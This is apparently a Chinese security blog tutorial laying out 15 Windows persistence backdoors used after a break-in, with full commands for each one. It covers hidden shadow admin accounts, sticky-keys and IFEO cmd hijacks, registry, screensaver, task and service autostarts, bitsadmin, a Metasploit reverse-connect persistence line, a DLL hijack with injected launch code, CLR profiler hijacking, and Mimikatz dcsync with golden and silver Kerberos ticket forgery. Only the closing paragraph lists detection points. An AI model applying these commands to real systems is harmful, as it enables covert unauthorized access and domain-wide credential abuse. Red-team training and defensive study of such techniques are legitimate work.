原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247489979&idx=1&sn=50707dc9bd641affe00ab896ed97bdb9&chksm=c018d3b3f76f5aa55214b529ade8756afbc612dda73eea486fb515adc77b6ee8fc920d9ab0a9

# 10 内网渗透权限维持：15 种 Windows 后门手法，从影子账户到黄金票据

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-24 08:30

![封面图](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_01.jpg)


拿到系统权限只是开始，能不能留住它才是分水岭。机器一重启、管理员一改密、杀软一扫，之前辛辛苦苦拿到的会话就全没了，又得从头再来一遍。

这篇把 Windows 下常用的权限维持手法一次收齐，一共 15 种：从本地层面的影子账户、粘滞键、映像劫持、注册表自启、屏保、计划任务、服务、组策略、bitsadmin、MSF persistence，到代码加载层面的 DLL 劫持和 CLR 劫持，最后是域环境的两张王牌——黄金票据和白银票据。每一种都写清了注册表位置、完整命令和实测截图。

前提说明：这些手法基本都需要管理员或 SYSTEM 权限；票据伪造部分还需要域环境（域 SID、域名、krbtgt 或服务账号的哈希）。本地持久化和域级持久化是两条线，按手上拿到的权限取用即可。

## 一、影子账户

思路是建一个带 `$` 后缀的隐藏用户（`net user` 列不出来），再加进管理员组，最后把 Administrator 的权限数据复制过来、删掉账户再从注册表恢复，成为只在注册表里存在的"幽灵管理员"。

**第一步：创建隐藏用户并加入管理员组。**

```
net user test$ 123456 /add
net localgroup administrators test$ /add
```

创建成功后用 `net user` 命令查不到这个用户：

![net user 查不到 test$ 用户](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_02.png)

但在计算机管理页面里还是能看到它：

![计算机管理中仍可见隐藏用户](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_03.png)

**第二步：改 SAM 权限。** 打开注册表 `HKEY_LOCAL_MACHINE\SAM\SAM`，修改 SAM 权限，给 administrators 完全控制：

![修改 SAM 权限给 administrators 完全控制](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_04.png)

**第三步：复制权限数据。** 把 Administrator 用户对应项的 `F` 数据值，复制到 test$ 用户对应项的 `F` 数据值：

![复制 Administrator 的 F 数据值到 test$](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_05.png)

**第四步：导出注册表项。** 把 test$ 及其对应的 `000003F1` 项分别导出，命名为 test.reg 和 1.reg：

![导出 test$ 对应项](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_06.png)

![导出 000003F1 项](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_07.png)

**第五步：删除用户再导入。** 删掉 test$ 账户，把两个 reg 文件导回注册表：

```
net user test$ /del
regedit /s test.reg
regedit /s 1.reg
```

![删除 test$ 用户](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_08.png)

![导入两个注册表文件](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_09.png)

**结果：** 用户组里已经看不到 test$，只有在注册表里还能找到它：

![用户组不可见，仅注册表存在](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_10.png)

## 二、粘滞键后门

粘滞键是电脑上的一种辅助快捷键，专为同时按多个键有困难的人设计，一般连按五次 Shift 就会弹出提示。它的程序是 `c:\windows\system32\sethc.exe`——把它的位置用 cmd 顶掉，就成了一个不用登录就能触发的后门。

**操作：** 先把原程序改名备份，再把 cmd 复制成 sethc.exe：

```
move sethc.exe sethc1.exe
copy cmd.exe sethc.exe
```

此时在登录界面连按五次 Shift 就能调出 cmd，而且不需要登录：

![连按五次 Shift 弹出 cmd](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_11.png)

![未登录状态下执行命令](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_12.png)

## 三、logon scripts 后门

Windows 登录脚本在用户登录时触发，关键在于 **Logon Scripts 优先于杀毒软件执行**，能绕开杀软对敏感操作的拦截。

**注册表位置：**`HKEY_CURRENT_USER\Environment`，创建 `UserInitMprLogonScript` 键，值指向要启动的程序：

```
REG ADD "HKEY_CURRENT_USER\Environment" /v UserInitMprLogonScript /t REG_SZ /d "C:\666.exe"
```

![写入 UserInitMprLogonScript 键](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_13.png)

重启后程序自动上线：

![重启后自动上线](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_14.png)

## 四、映像劫持

「映像劫持」也就是 IFEO（Image File Execution Options）。它本来的用途是为那些在默认环境下可能出错的程序提供特殊运行环境设定，Windows 通过这个注册表项、以**忽略路径只匹配文件名**的方式控制程序载入——也就是说，不管程序放在哪个路径，只要名字对得上，就会被接管。

**注册表位置：**`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\`

**操作：** 在此位置添加项 `sethc.exe`，再添加 `debugger` 键，值为 `c:\windows\system32\cmd.exe`：

![添加 sethc.exe 项与 debugger 键](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_15.png)

此时在登录界面点击五次 Shift，打开的就不是粘滞键而是 cmd：

![添加 sethc.exe 项与 debugger 键](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_16.png)

## 五、注册表自启动后门

**位置一：Run 键。**`HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`，添加键 `test1`，值为后门程序路径：

```
REG ADD "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v test1 /t REG_SZ /d "C:\666.exe"
```

![Run 键写入自启动项](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_17.png)

重启后自动运行后门程序：

![重启后自动运行](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_18.png)

**位置二：Winlogon 的 Userinit。**`HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`，修改 `Userinit` 的值，重启就会自动运行指定程序：

![修改 Winlogon 下 Userinit 的值](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_19.png)

![重启后生效](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_20.png)

## 六、屏幕保护程序后门

屏幕保护是 Windows 的省电功能，一段时间不活动后就播放屏保动画。它之所以能被滥用成持久化手段，是因为屏保本身就是带 `.scr` 扩展名的可执行文件，由 `scrnsave.scr` 调用执行。

**注册表位置：**`HKEY_CURRENT_USER\Control Panel\Desktop`，几个关键值：

• `SCRNSAVE.EXE`：默认的屏保程序，改成恶意程序路径即可

• `ScreenSaveActive`：屏保开关，1 开启、0 关闭

• `ScreenSaverTimeout`：触发屏保的空闲秒数，默认 900（15 分钟）

• `ScreenSaverIsSecure`：默认 0，表示解锁不需要密码

查看当前配置：

![查看屏保相关注册表值](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_21.png)

把 `SCRNSAVE.EXE` 指向后门程序，等屏保时间一到就自动执行：

```
reg add "HKEY_CURRENT_USER\Control Panel\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "c:\666.exe" /f
```

![写入屏保后门路径](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_22.png)

![屏保触发后程序执行](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_23.png)

## 七、计划任务后门

用 `schtasks` 建一个定时任务，让后门程序按周期反复执行——这里设为每 5 分钟跑一次 666.exe：

```
schtasks /Create /tn Updater /tr c:\666.exe /sc minute /mo 5
```

![创建 Updater 计划任务](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_24.png)

![任务列表中出现 Updater](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_25.png)

![定时触发执行](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_26.png)

## 八、服务自启动后门

自启动服务在系统启动后于后台加载指定程序。我们可以把 exe 注册成服务，也可以把 dll 注册成服务。

```
sc create test binpath= c:\666.exe
sc config test start= auto
net start test
```

注意 `binpath=`、`start=` 这些等号后面必须带一个空格，这是 sc 命令的语法要求，漏了会直接报错。

![创建 test 服务](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_27.png)

![配置为自动启动并启动服务](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_28.png)

## 九、黄金票据

黄金票据针对的是 Kerberos 认证的源头。Client 通过 AS（身份认证服务）认证后，AS 会下发一个 Logon Session Key 和 TGT；而 Logon Session Key 并不保存在 KDC 中，`krbtgt` 的 NTLM Hash 又长期固定——所以只要拿到 krbtgt 的 Hash，就能自己伪造 TGT 和 Logon Session Key，直接进入 Client 与 TGS 的交互环节。有了金票就跳过了 AS 验证，不用校验账号密码，**域管改密码也不影响**。

**利用三要素：**

1. 域 SID

2. 域名称

3. krbtgt 的 NTLM Hash 或 AES256 值

**先看没有票据时的状态**——未注入票据访问域控会被拒绝：

![未注入票据访问域控被拒绝](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_29.png)

**取 krbtgt 的 NTLM Hash：**

```
lsadump::dcsync /domain:<域名> /user:krbtgt
```

![dcsync 获取 krbtgt 哈希](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_30.png)

**清空当前票据：**

```
kerberos::purge
```

![purge 清空票据](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_31.png)

**生成黄金票据：**

```
kerberos::golden /admin:<用户名> /domain:<域名> /sid:<域SID> /krbtgt:<krbtgt 的 NTLM Hash> /ticket:<票据名>
```

![生成黄金票据](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_32.png)

**导入票据：**

```
kerberos::ptt Administrator.kirbi
```

![ptt 导入票据](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_33.png)

![导入过程回显](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_34.png)

票据注入成功：

![票据注入成功](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_35.png)

## 十、白银票据

如果说黄金票据伪造的是 TGT，那白银票据伪造的就是 ST。Kerberos 认证的第三步，Client 带着 ST 和 Authenticator 向某个服务发起请求，服务端用自己的 Master Key 解密 ST 拿到 Session Key，再用 Session Key 解密 Authenticator 验证身份——也就是说，**只要知道服务账号的 Hash 就能伪造 ST，而且整个流程不经过 KDC**。代价是伪造的票据只对特定服务有效。

白银票据常用服务对照：

| 服务场景 | 可伪造的 Silver Ticket 服务类型 |
| --- | --- |
| WMI | HOST、RPCSS |
| PowerShell Remoting | HOST、HTTP |
| WinRM | HOST、HTTP |
| Scheduled Tasks | HOST |
| Windows File Share (CIFS) | CIFS |
| LDAP operations（包括 Mimikatz DCSync） | LDAP |
| Windows Remote Server Administration Tools | RPCSS、LDAP、CIFS |

![白银票据常用服务对照表](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_36.png)

**利用四要素：**

1. 目标服务器的全域名

2. 域 SID

3. 可利用的服务

4. 服务账号的 NTLM Hash

**演示：伪造 CIFS 权限。** CIFS 用于主机之间的文件共享，伪造出 CIFS 票据后就能直接访问目标机器的共享目录：

```
kerberos::golden /domain:<域名> /sid:<域SID> /target:<目标服务器主机名> /service:<服务类型> /rc4:<服务账号的 NTLM Hash> /user:<用户名> /ptt
```

![生成 CIFS 白银票据](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_37.png)

此时就可以访问目标机器的共享目录了：

![访问目标共享目录](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_38.png)

## 十一、组策略设置脚本启动

**第一步：写脚本。** 这里做一个添加隐藏用户的脚本：

```
@echo off
net user test$ Test123456. /add
net localgroup administrators test$ /add
exit
```

**第二步：配组策略。** 打开组策略的「启动/关机」脚本配置，把这个脚本加进去，关机时就会自动执行：

![打开组策略脚本配置](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_39.png)

![添加启动/关机脚本](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_40.png)

![脚本配置完成](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_41.png)

## 十二、bitsadmin

BITS（后台智能传送服务）是 Windows 的下载组件，能在前台或后台异步传输文件，并在重启或重连网络后**自动恢复传输**。它有个 `SetNotifyCmdLine` 参数可以指定任务状态变化时执行的命令行——这就成了持久化的入口。

**常用命令：**

```
bitsadmin /create [type] DisplayName    :: 创建一个任务
bitsadmin /cancel                       :: 删除一个任务
bitsadmin /list /allusers /verbose      :: 列出所有任务
bitsadmin /AddFile                      :: 给任务 test 添加一个下载文件
bitsadmin /SetNotifyCmdLine [ProgramParameters]  :: 设置任务完成或状态变化时执行的命令行
bitsadmin /Resume                       :: 激活队列中的新任务或挂起任务
bitsadmin /reset /allusers              :: 删除所有任务
bitsadmin /complete                     :: 完成某个任务
```

**演示：**

```
bitsadmin /create test
bitsadmin /addfile test c:\windows\system32\calc.exe c:\Users\ndsec\Desktop\calc.exe
bitsadmin /SetNotifyCmdLine test cmd.exe "cmd.exe /c calc.exe"
bitsadmin /resume test
```

![创建 bitsadmin 任务](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_42.png)

![添加文件并设置通知命令行](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_43.png)

![任务执行回显](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_44.png)

## 十三、msf persistence 后门

用 Metasploit 的 persistence 模块一键生成后门，参数含义先理清楚：

• `-A`：自动启动匹配的 exploit/multi/handler 去连接代理

• `-L`：目标主机中写入有效负载的位置，不指定则用 `%TEMP%`

• `-P`：使用的有效负载，默认 `windows/meterpreter/reverse_tcp`

• `-S`：启动时以服务方式自动启动代理（具有 SYSTEM 权限）

• `-T`：备用的可执行模板

• `-U`：用户登录时自动启动代理

• `-X`：系统启动时自动启动代理

• `-h`：帮助菜单

• `-i`：每次连接尝试之间的间隔秒数

• `-p`：Metasploit 监听的端口

• `-r`：Metasploit 所在系统的 IP

**演示：** 在目标机创建一个 vbs 后门，每 5 秒回连一次：

```
run persistence -S -U -X -i 5 -p 55555 -r 192.168.1.128
```

![执行 persistence 生成后门](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_45.png)

![后门创建完成](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_46.png)

监听 55555 端口，成功上线：

![监听端口成功上线](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_47.png)

## 十四、DLL 劫持

DLL（动态链接库）是 Windows 的共享库文件。很多应用程序并不是完整的可执行文件，而是拆成若干独立的 DLL 放在系统中，程序运行时按名字去调用——这个「按名字找文件」的机制，就是劫持的立足点。

**DLL 加载顺序（Windows XP SP2 之前）：**

1. 进程对应的应用程序所在目录

2. 当前目录（Current Directory）

3. 系统目录（通过 `GetSystemDirectory` 获取）

4. 16 位系统目录

5. Windows 目录（通过 `GetWindowsDirectory` 获取）

6. `PATH` 环境变量中的各个目录

**DLL 加载顺序（Windows XP SP2 之后）：** 启用 SafeDllSearchMode（默认开启），注册表位置 `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager\SafeDllSearchMode`，键值为 1：

1. 进程对应的应用程序所在目录（可理解为程序安装目录，如 `C:\Program Files\uTorrent`）

2. 系统目录（即 `%windir%\system32`）

3. 16 位系统目录（即 `%windir%\system`）

4. Windows 目录（即 `%windir%`）

5. 当前目录（运行的文件所在目录，如 `C:\Documents and Settings\Administrator\Desktop\test`）

6. `PATH` 环境变量中的各个目录

**Win7 以上版本：** 系统不再使用 SafeDllSearchMode，改用 KnownDLLs——凡是此项下登记的 DLL，都禁止从 exe 自身目录调用，只能从 `SYSTEM32` 目录调用。注册表位置：`HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`。

**演示：劫持极速 PDF 阅读器。**

**第一步：找可劫持的 DLL。** 用 Process Explorer 分析，锁定 `sqlite3.dll`：

![Process Explorer 分析 DLL 依赖](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_48.png)

![锁定可劫持的 sqlite3.dll](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_49.png)

**第二步：转工程文件。** 用 AheadLib 把 sqlite3.dll 转成 cpp 文件：

![AheadLib 转换 sqlite3.dll](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_50.png)

**第三步：插后门代码。** 用 Visual Studio 打开 cpp，插入要执行的代码，重新生成 dll：

```
STARTUPINFO si = { sizeof(si) };
PROCESS_INFORMATION pi;
CreateProcess(TEXT("C:\\666.exe"), NULL, NULL, NULL, false, 0, NULL, NULL, &si, &pi);
```

![在 cpp 中插入后门代码](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_51.png)

**第四步：替换原文件。** 新的 dll 改名成 sqlite3.dll，旧的改名成 sqlite3Org.dll 留作备份：

![替换 sqlite3.dll 并备份原文件](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_52.png)

**第五步：触发。** 打开极速 PDF 阅读器，后门随之执行、成功上线：

![打开 PDF 阅读器触发上线](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_53.png)

![上线成功](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_54.png)

## 十五、CLR 劫持

CLR 全称 Common Language Runtime（公共语言运行时），是 .NET Framework 的主要执行引擎，职责之一就是监视程序运行。利用它的加载机制，可以让系统在执行 .NET 程序之前先执行一个指定的 dll。

**第一步：改注册表。** 位置 `HKEY_CURRENT_USER\Software\Classes\CLSID\`，写入 `InProcServer32` 的默认值和 `ThreadingModel`：

```
REG ADD "HKEY_CURRENT_USER\Software\Classes\CLSID\{11111111-1234-1234-1234-111111111111}\InProcServer32" /VE /T REG_SZ /D "C:\test.dll" /F
REG ADD "HKEY_CURRENT_USER\Software\Classes\CLSID\{11111111-1234-1234-1234-111111111111}\InProcServer32" /V ThreadingModel /T REG_SZ /D Apartment /F
```

![写入 CLR 劫持注册表项](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_55.png)

**第二步：配置全局环境变量。** 不配的话只在当前 cmd 窗口里劫持 .NET 程序；配上全局变量后，直接执行 powershell 就能上线：

```
SETX COR_ENABLE_PROFILING 1 /M
SETX COR_PROFILER {11111111-1234-1234-1234-111111111111} /M
```

![配置 CLR 环境变量](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_56.png)

![执行 powershell 触发上线](10_内网渗透权限维持：15_种_Windows_后门手法，从影子账户到黄金票据_img_57.png)

## 写在最后

15 种手法看下来，其实可以归成四类：**账户类**（影子账户）、**登录入口类**（粘滞键、映像劫持、logon scripts）、**自启类**（Run、Winlogon、屏保、计划任务、服务、组策略、bitsadmin、MSF persistence）、**代码加载类**（DLL 劫持、CLR 劫持），再加上域环境的**票据类**（黄金、白银）。

归类之后规律就很清楚了：权限维持的本质，是找一个系统「必然执行」的入口，然后把恶意程序塞进去。自启项、服务、计划任务、登录脚本、屏保、DLL 加载、Kerberos 票据——全都是系统绕不开的固定流程，改动它们就等于改动系统的行为链。

防御思路反过来用就好：把上面每一个入口的变更都纳入监控——注册表 Run/Winlogon/IFEO 键值、SAM 权限变动、sethc.exe 被替换、新增服务与计划任务、非系统目录的 DLL 写入、异常的 Kerberos 票据请求（尤其是 krbtgt Hash 的使用）。这些点守住，绝大多数手法落地的那一刻就会暴露。

手法多不等于都要用，实战中挑两三种配合使用、互相兜底就够；更重要的是弄懂每个入口「为什么能被利用」，遇到新的系统版本也知道该往哪找。
